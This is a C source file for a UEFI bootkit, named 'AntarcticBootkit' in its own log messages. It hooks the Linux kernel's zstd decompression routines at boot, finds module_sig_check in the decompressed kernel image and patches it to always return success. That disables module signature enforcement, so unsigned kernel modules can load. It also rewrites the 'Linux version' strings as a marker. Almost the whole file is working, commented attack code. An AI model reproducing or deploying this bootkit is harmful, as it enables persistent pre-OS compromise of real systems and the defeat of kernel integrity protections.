// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------



/**
	@file

	Hooks Linux Vmlinuz
**/



// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------
// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------



// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Uefi.h
// Root include file for Mde Package UEFI, UEFI_APPLICATION type modules. This is the include file for any module of type UEFI and UEFI_APPLICATION. Uefi modules only use types defined via this include file and can be ported easily to any environment.
#include <Uefi.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiBootServicesTableLib.h
// Provides a service to retrieve a pointer to the EFI Boot Services Table. Only available to DXE and UEFI module types.
#include <Library/UefiBootServicesTableLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiLib.h
// Provides library functions for common UEFI operations. Only available to DXE and UEFI module types. The UEFI Library provides functions and macros that simplify the development of UEFI Drivers and UEFI Applications. These functions and macros help manage EFI events, build simple locks utilizing EFI Task Priority Levels (TPLs), install EFI Driver Model related protocols, manage Unicode string tables for UEFI Drivers, and print messages on the console output and standard error devices.
#include <Library/UefiLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/BaseMemoryLib.h
// Provides copy memory, fill memory, zero memory, and GUID functions. The Base Memory Library provides optimized implementations for common memory-based operations. These functions should be used in place of coding your own loops to do equivalent common functions. This allows optimized library implementations to help increase performance.
#include <Library/BaseMemoryLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/MemoryAllocationLib.h
// Provides services to allocate and free memory buffers of various memory types and alignments. The Memory Allocation Library abstracts various common memory allocation operations. This library allows code to be written in a phase-independent manner because the allocation of memory in PEI, DXE, and SMM (for example) is done via a different mechanism. Using a common library interface makes it much easier to port algorithms from phase to phase.
#include <Library/MemoryAllocationLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/DevicePathLib.h
// Provides library functions to construct and parse UEFI Device Paths. This library provides defines, macros, and functions to help create and parse EFI_DEVICE_PATH_PROTOCOL structures.
#include <Library/DevicePathLib.h>



// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------
// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------



#include <Modules/Module0_PreBoot/Functions/Utils/Utils03Debug.h>
#include <Modules/Module1_Boot/Utils/Utils02Memory.h>
#include <Modules/Module1_Boot/Utils/Utils03Headers.h>
#include <Modules/Module1_Boot/Utils/Utils04Pattern.h>
#include <Modules/Module1_Boot/Utils/Utils05Address.h>
#include <Modules/Module1_Boot/Utils/Utils06Hooks.h>
#include <Modules/Module1_Boot/Utils/Utils07Signatures.h>
#include <Modules/Module1_Boot/Hooks/Hooks00Asm.h>
#include <Modules/Module1_Boot/Hooks/Hooks03Linux02Vmlinuz.h>
#include <Modules/Module1_Boot/Hooks/Hooks03Linux03Vmlinux.h>



// START -> GLOBAL VARIABLES ------------------------------------------------------------------------------------------------------------------
// START -> GLOBAL VARIABLES ------------------------------------------------------------------------------------------------------------------



UINT8* Global_HooksLinuxVmlinuz_KernelDstBuffer = NULL;
UINT64 Global_HooksLinuxVmlinuz_KernelDstSize = 0;



// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------
// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------



/**
	@brief          Minimal pass-through hook for the Linux kernel's unzstd function.
	@details        This function is installed as an inline hook over the unzstd prologue inside the vmlinuz decompression stub. It captures the real SysV ABI arguments from their registers, restores the original prologue bytes to prevent re-entry, and immediately forwards the call to the original unzstd via a SysV-ABI-aware ASM stub. No payload is applied. This hook exists solely as a interception point, the original decompression behaviour is preserved entirely and the return value is forwarded unmodified.


	@param[in]      InputBuffer                 Unused - real value captured from rdi via Boot_HooksAsm_AsmReadRdi().
	@param[in]      InputLength                 Unused - real value captured from rsi via Boot_HooksAsm_AsmReadRsi().
	@param[in]      Fill                        Unused - real value captured from rdx via Boot_HooksAsm_AsmReadRdx().
	@param[in]      Flush                       Unused - real value captured from rcx via Boot_HooksAsm_AsmReadRcx().
	@param[in]      OutputBuffer                Unused - real value captured from r8  via Boot_HooksAsm_AsmReadR8().
	@param[out]     OutputLength                Unused - real value captured from r9  via Boot_HooksAsm_AsmReadR9().
	@param[in]      ErrorCallback               Unused - always forwarded as NULL (direct buffer mode).


	@retval         INT64                       Return value of the original unzstd call, forwarded unmodified.
**/
INT64
Boot_HooksLinuxKernel_Vmlinuz_Unzstd(
	IN              UINT8                       *InputBuffer,
	IN              INT64                       InputLength,
	IN              INT64                       (*Fill)(VOID*, UINT64),
	IN              INT64                       (*Flush)(VOID*, UINT64),
	IN              UINT64                      OutputBuffer,
	OUT             UINTN                       *OutputLength,
	IN              VOID                        (*ErrorCallback)(CHAR8*)
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Read REAL arguments from SysV ABI registers
	// These MUST be the very first instructions in the function body, before ANY other C code, variable declarations, or function calls. Any C statement before these will corrupt the registers.

	// InputBuffer
	UINT64 rdi = Boot_HooksAsm_AsmReadRdi();
	// InputLength
	UINT64 rsi = Boot_HooksAsm_AsmReadRsi();
	// Fill
	UINT64 rdx = Boot_HooksAsm_AsmReadRdx();
	// Flush
	UINT64 rcx = Boot_HooksAsm_AsmReadRcx();
	// OutputBuffer
	UINT64 r8 = Boot_HooksAsm_AsmReadR8();
	// OutputLength
	UINT64 r9 = Boot_HooksAsm_AsmReadR9();

	// Convenience conversions for human-readable logging
	UINT64 InputLengthKB = (UINT64)rsi / 1024;
	UINT64 InputLengthMB = (UINT64)rsi / (1024 * 1024);


	// ---------------------------------------------------------------------------------------------------------------------
	// Print intercepted arguments
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (Unzstd) - Intercepted arguments:\r\n");
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (Unzstd) - InputBuffer    (rdi) = 0x%lx\r\n", rdi);
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (Unzstd) - InputLength    (rsi) = 0x%lx (%lu KB / %lu MB)\r\n", rsi, InputLengthKB, InputLengthMB);
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (Unzstd) - Fill           (rdx) = 0x%lx%s\r\n", rdx, rdx == 0 ? L" (NULL - direct buffer mode)" : L"");
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (Unzstd) - Flush          (rcx) = 0x%lx%s\r\n", rcx, rcx == 0 ? L" (NULL - direct buffer mode)" : L"");
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (Unzstd) - OutputBuffer   (r8)  = 0x%lx\r\n", r8);
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (Unzstd) - OutputLength   (r9)  = 0x%lx%s\r\n", r9, r9 == 0 ? L" (NULL)" : L"");
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (Unzstd) - ErrorCallback  (stk) = not read\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Restore original bytes at the Unzstd prologue before calling through
	// Prevents infinite recursion, the hook only needs to fire once per boot
	Boot_UtilsMemory_CopyMemory(Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd, Global_UtilsHooks_BackupBytes_Vmlinuz_Unzstd, sizeof(Global_UtilsHooks_FauxCallHookTemplate));


	// ---------------------------------------------------------------------------------------------------------------------
	// Call the original unzstd via SysV-ABI-aware ASM stub
	// After this returns, ZstdDecompressDctx will have been called internally and the globals will be populated
	INT64 Result = Boot_HooksAsm_CallSysV_Vmlinuz_Unzstd((UINT8*)rdi, (INT64)rsi, (INT64(*)(VOID*, UINT64))rdx, (INT64(*)(VOID*, UINT64))rcx, (UINT64)r8, (UINTN*)r9, NULL);


	// ---------------------------------------------------------------------------------------------------------------------
	// Print globals populated by ZstdDecompressDctx during the call
	// Global_HooksLinuxVmlinuz_KernelDstBuffer and Global_HooksLinuxVmlinuz_KernelDstSize are set inside the ZstdDecompressDctx hook which fires as part of the decompression chain triggered above, confirming the decompressed vmlinux location
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (Unzstd) - Post-call:\r\n");
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"Global_HooksLinuxVmlinuz_KernelDstBuffer = %p\r\n",  Global_HooksLinuxVmlinuz_KernelDstBuffer);
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"Global_HooksLinuxVmlinuz_KernelDstSize   = 0x%lx (%lu MB)\r\n", Global_HooksLinuxVmlinuz_KernelDstSize, Global_HooksLinuxVmlinuz_KernelDstSize / (1024 * 1024));
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"Result                 = 0x%lx\r\n", (UINT64)Result);


	// ---------------------------------------------------------------------------------------------------------------------
	// Return
	return Result;
}



/**
	@brief          Hook for the Linux kernel's zstd_decompress_dctx function, invoked during vmlinuz decompression.
	@details        This function is installed as an inline hook over the zstd_decompress_dctx prologue inside the vmlinuz decompression stub. When the stub calls zstd_decompress_dctx to decompress the embedded vmlinux image, execution is redirected here first. Because vmlinuz is a Linux ELF binary and follows the SysV AMD64 ABI, its function arguments are passed in registers (rdi, rsi, rdx, rcx, r8) rather than through the Microsoft x64 ABI stack slots that the UEFI/EDK2 compiler assumes. The real arguments must therefore be captured directly from those registers at the very start of the function body, before any C statement has a chance to clobber them. Once the arguments are saved, the hook: 1. Saves the destination buffer pointer and capacity to globals so they remain accessible after the call returns. 2. Restores the original bytes at the zstd_decompress_dctx prologue to prevent infinite recursion when the original function is invoked. 3. Calls the original zstd_decompress_dctx via a SysV-ABI-aware ASM stub, which correctly places all five arguments back into rdi/rsi/rdx/rcx/r8 before the call. 4. Scans the decompressed vmlinux image for the module_sig_check function using a known byte signature, resolves its function start by walking backwards to the push rbp prologue, and applies an inline patch (xor eax,eax; ret) that makes the function always return 0, effectively bypassing kernel module signature enforcement and enabling unsigned LKM loading. 5. Replaces every occurrence of the "Linux version" string inside the decompressed image with "L3nux version" as a recognisable signature confirming the bootkit payload was applied. The original return value (number of bytes decompressed) is preserved and forwarded to the caller without modification so that the rest of the decompression stub continues normally.


	@param[in]      DecompressContext           Unused - real value captured from rdi via Boot_HooksAsm_AsmReadRdi().
	@param[out]     DestinationBuffer           Unused - real value captured from rsi via Boot_HooksAsm_AsmReadRsi().
	@param[in]      DestinationCapacity         Unused - real value captured from rdx via Boot_HooksAsm_AsmReadRdx().
	@param[in]      SourceBuffer                Unused - real value captured from rcx via Boot_HooksAsm_AsmReadRcx().
	@param[in]      SourceSize                  Unused - real value captured from r8  via Boot_HooksAsm_AsmReadR8().


	@retval         UINTN                       The number of bytes written to the destination buffer, as returned by the original zstd_decompress_dctx. Forwarded unmodified to the caller.
**/
UINTN
Boot_HooksLinuxKernel_Vmlinuz_ZstdDecompressDctx(
	IN              VOID                        *DecompressContext,
	OUT             VOID                        *DestinationBuffer,
	IN              UINTN                       DestinationCapacity,
	IN              CONST VOID                  *SourceBuffer,
	IN              UINTN                       SourceSize
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Read REAL arguments from SysV ABI registers
	// vmlinuz follows the SysV AMD64 ABI: arguments are passed in rdi/rsi/rdx/rcx/r8, NOT in the Microsoft x64 stack slots that EDK2/UEFI assumes. The C parameter slots above are therefore meaningless and must be ignored.
	// These reads MUST be the very first instructions in the function body, any C statement, variable declaration, or function call before this point will clobber the registers and produce garbage values.

	// zstd_decompress_dctx(ZSTD_DCtx *dctx, void *dst, size_t dstCapacity, const void *src, size_t srcSize)

	// dctx, decompression context pointer
	UINT64 rdi = Boot_HooksAsm_AsmReadRdi();
	// dst, destination buffer for the decompressed vmlinux
	UINT64 rsi = Boot_HooksAsm_AsmReadRsi();
	// dstCapacity, maximum bytes the destination buffer can hold
	UINT64 rdx = Boot_HooksAsm_AsmReadRdx();
	// src, compressed vmlinux source blob
	UINT64 rcx = Boot_HooksAsm_AsmReadRcx();
	// srcSize, size of the compressed source blob
	UINT64 r8 = Boot_HooksAsm_AsmReadR8();

	// Convenience conversions for human-readable logging
	UINT64 DestinationCapacityKB = rdx / 1024;
	UINT64 DestinationCapacityMB = rdx / (1024 * 1024);
	UINT64 SourceSizeKB = r8 / 1024;
	UINT64 SourceSizeMB = r8 / (1024 * 1024);


	// ---------------------------------------------------------------------------------------------------------------------
	// Save destination buffer pointer and capacity to globals
	// The call to the original function will destroy these registers. Persisting the values in globals lets the post-call patching logic know where the decompressed vmlinux image lives in memory and how large it is.
	Global_HooksLinuxVmlinuz_KernelDstBuffer = (UINT8*)rsi;
	Global_HooksLinuxVmlinuz_KernelDstSize = rdx;


	// ---------------------------------------------------------------------------------------------------------------------
	// Hello
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Hello\r\n");

	// Registers
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Reading real arguments from SysV ABI registers\r\n");

	// Globals
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Saving destination buffer and capacity to globals before call\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Variables

	// Will hold the byte count returned by the original zstd_decompress_dctx
	UINTN Result = 0;


	// ---------------------------------------------------------------------------------------------------------------------
	// Print intercepted arguments
	// Logged before the original call so that if anything goes wrong inside zstd we still have a record of exactly what we intercepted
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Intercepted arguments:\r\n");
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - DecompressContext   (rdi) = 0x%lx\r\n", rdi);
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - DestinationBuffer   (rsi) = 0x%lx\r\n", rsi);
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - DestinationCapacity (rdx) = 0x%lx (%lu KB / %lu MB)\r\n", rdx, DestinationCapacityKB, DestinationCapacityMB);
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - SourceBuffer        (rcx) = 0x%lx\r\n", rcx);
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - SourceSize          (r8)  = 0x%lx (%lu KB / %lu MB)\r\n", r8, SourceSizeKB, SourceSizeMB);


	// ---------------------------------------------------------------------------------------------------------------------
	// Restore original bytes at the ZstdDecompressDctx prologue
	// The hook was installed by overwriting the first N bytes of zstd_decompress_dctx with a faux-call trampoline.
	// Before we call through to the original we must restore those bytes, otherwise the original will immediately re-enter this hook and loop infinitely. After the call returns we do NOT re-install the hook, one intercept per boot is sufficient; the decompression only happens once.
	Boot_UtilsMemory_CopyMemory(Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx, Global_UtilsHooks_BackupBytes_Vmlinuz_ZstdDecompressDctx, sizeof(Global_UtilsHooks_FauxCallHookTemplate));


	// ---------------------------------------------------------------------------------------------------------------------
	// Call the original zstd_decompress_dctx
	// We cannot call the function pointer directly with a normal C call because the compiler would emit a Microsoft x64 ABI call (arguments on the stack / in rcx,rdx,r8,r9) and the callee expects SysV (rdi,rsi,rdx,rcx,r8).
	// Boot_HooksAsm_CallSysV_Vmlinuz_ZstdDecompressDctx is a hand-written MASM stub that correctly loads all five arguments into the right SysV registers before transferring control to the original function pointer.
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Calling original vmlinuz >> zstd_decompress_dctx via SysV ASM stub\r\n");

	Result = Boot_HooksAsm_CallSysV_Vmlinuz_ZstdDecompressDctx((VOID*)rdi, (VOID*)rsi, (UINTN)rdx, (CONST VOID*)rcx, (UINTN)r8);


	// ---------------------------------------------------------------------------------------------------------------------
	// Result
	// This is the number of bytes written to the destination buffer (the decompressed vmlinux size).
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Original returned: 0x%lx (%lu bytes decompressed)\r\n", (UINT64)Result, (UINT64)Result);


	// ---------------------------------------------------------------------------------------------------------------------
	// Scan decompressed vmlinux for the module_sig_check pattern
	// Now that the original has returned, Global_HooksLinuxVmlinuz_KernelDstBuffer contains the full decompressed vmlinux image and Result holds its exact byte size, we use that as the scan bound.
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Scanning decompressed vmlinux for vmlinux >> module_sig_check pattern\r\n");
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Scan base: %p size: 0x%lx (%lu MB)\r\n", Global_HooksLinuxVmlinuz_KernelDstBuffer, (UINT64)Result, (UINT64)Result / (1024 * 1024));

	VOID *ModuleSigCheckAddr = NULL;

	// Boot_UtilsPattern_FindPattern takes a UINT32 size, clamp Result to UINT32_MAX as a safeguard, even though a decompressed kernel image will never be anywhere near 4 GB in practice
	UINT32 ScanSize = (Result > 0xFFFFFFFFUL) ? 0xFFFFFFFFUL : (UINT32)Result;

	EFI_STATUS ScanStatus = Boot_UtilsPattern_FindPattern(Global_UtilsSignatures_Signature_Vmlinux_ModuleSigCheck, 0xCC, (UINT32)sizeof(Global_UtilsSignatures_Signature_Vmlinux_ModuleSigCheck), Global_HooksLinuxVmlinuz_KernelDstBuffer, ScanSize, &ModuleSigCheckAddr);

	// Failed
	if (EFI_ERROR(ScanStatus) || ModuleSigCheckAddr == NULL)
	{
		// Pattern not found, either the signature needs updating for this kernel version, or the decompression failed and the buffer does not contain a valid vmlinux image
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - vmlinux >> module_sig_check pattern not found in decompressed vmlinux\r\n");
	}
	// Success
	else
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - vmlinux >> module_sig_check pattern found at %p (offset from base: 0x%lx)\r\n", ModuleSigCheckAddr, (UINT64)((UINT8*)ModuleSigCheckAddr - Global_HooksLinuxVmlinuz_KernelDstBuffer));


		// -----------------------------------------------------------------------------------------------------------------
		// Resolve the module_sig_check function start address
		// The pattern match lands somewhere inside the function body, not necessarily at its entry point. Boot_UtilsAddress_FindStartAddressLinuxKernel walks backwards byte-by-byte from the match address towards the image base, looking for the canonical x86-64 function prologue (push rbp / 55) that marks the start of the function. The image base is passed as the lower bound so the walk never escapes the mapped region.
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Resolving vmlinux >> module_sig_check function start by walking backwards from pattern match at %p\r\n", ModuleSigCheckAddr);

		Global_UtilsHooks_OriginalPointer_Vmlinux_ModuleSigCheck = Boot_UtilsAddress_FindStartAddressLinuxKernel((CONST UINT8*)Global_HooksLinuxVmlinuz_KernelDstBuffer, (CONST UINT8*)ModuleSigCheckAddr);

		// Failed
		if (Global_UtilsHooks_OriginalPointer_Vmlinux_ModuleSigCheck == NULL)
		{
			// Walk-back failed, could not find a push rbp prologue between the match and the image base.
			// This can happen intermittently if the preceding function ends with padding that resembles a prologue, or if the kernel was compiled without frame pointers. Skipping the patch is safer than writing to an incorrect address.
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Could not resolve vmlinux >> module_sig_check function start, skipping patch\r\n");
		}
		// Success
		else
		{
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - vmlinux >> module_sig_check function start resolved at %p (offset from base: 0x%lx)\r\n", Global_UtilsHooks_OriginalPointer_Vmlinux_ModuleSigCheck, (UINT64)((UINT8*)Global_UtilsHooks_OriginalPointer_Vmlinux_ModuleSigCheck - Global_HooksLinuxVmlinuz_KernelDstBuffer));


			// -------------------------------------------------------------------------------------------------------------
			// Apply inline patch: xor eax, eax; ret, force module_sig_check to always return 0 (success)
			// module_sig_check returns 0 on success and a negative errno on failure. By replacing its prologue with xor eax,eax (31 C0) followed by ret (C3) we make it unconditionally report success, allowing the kernel module loader to accept any LKM regardless of whether it carries a valid signature. The trailing 0x90 NOPs pad the patch to 12 bytes to cover the original prologue cleanly without leaving a partial instruction behind.

			// 31 C0           xor eax, eax    ; return value = 0 (GOOD_SIGNATURE / no error)
			// C3              ret             ; return immediately, skip all signature verification
			// 90 90 90 ...    nop * 9         ; pad to 12 bytes, overwrite remainder of original prologue
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Applying inline patch to vmlinux >> module_sig_check (xor eax,eax; ret)\r\n");

			STATIC CONST UINT8 InlinePatch[] = { 0x31, 0xC0, 0xC3, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90 };
			CopyMem(Global_UtilsHooks_OriginalPointer_Vmlinux_ModuleSigCheck, InlinePatch, sizeof(InlinePatch));

			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Inline patch applied at %p\r\n", Global_UtilsHooks_OriginalPointer_Vmlinux_ModuleSigCheck);
		}
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Replace all "Linux version" strings with "L3nux version" as a bootkit signature
	// The "Linux version ..." banner appears multiple times in vmlinux, in the UTS banner, in /proc/version, and in various other places. Replacing every occurrence with "L3nux version" (same length, safe in-place) leaves a visible mark in uname -a and sudo dmesg | grep version output that confirms this boot was served by the bootkit. Same-length replacement is mandatory here: a length mismatch would shift surrounding bytes and corrupt the binary layout of the image.
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Patching all Linux version strings in decompressed vmlinux\r\n");

	UINTN PatchCount = Boot_UtilsPattern_ReplaceAllOccurrencesOfString(Global_HooksLinuxVmlinuz_KernelDstBuffer, (UINT64)Result, "Linux version", "L3nux version");

	// Failed
	if (PatchCount == 0)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - No Linux version strings found or patched\r\n");
	}
	// Success
	else
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Patched %u Linux version string occurrences\r\n", (UINT32)PatchCount);
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Bye
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LinuxKernelVmlinuZ.c] (ZstdDecompressDctx) - Bye\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Return
	return Result;
}



// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------
